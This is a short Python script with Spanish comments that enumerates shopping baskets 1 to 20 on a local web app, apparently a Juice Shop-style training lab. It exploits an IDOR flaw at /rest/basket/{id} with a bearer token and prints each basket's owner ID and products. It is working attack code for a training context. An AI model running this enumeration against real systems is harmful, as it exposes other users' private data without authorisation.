import requests

# Token JWT de sesión. Va como placeholder: NUNCA subas el token real a GitHub.
token = "<TU_JWT_AQUI>"
headers = {"Authorization": "Bearer " + token}

# Recorremos las cestas de la 1 a la 20 explotando el IDOR (GET /rest/basket/{id})
for i in range(1, 21):
    url = "http://localhost:3000/rest/basket/" + str(i)
    r = requests.get(url, headers=headers)

    if r.status_code != 200:      # si esa cesta no existe o da error, la saltamos
        continue

    data = r.json().get("data")
    if not data:                  # cesta vacía o sin datos, saltamos
        continue

    user_id = data.get("UserId")
    productos = data.get("Products", [])

    print("=== Cesta", i, "| UserId:", user_id, "===")
    for p in productos:
        print("   -", p.get("name"))
    print()
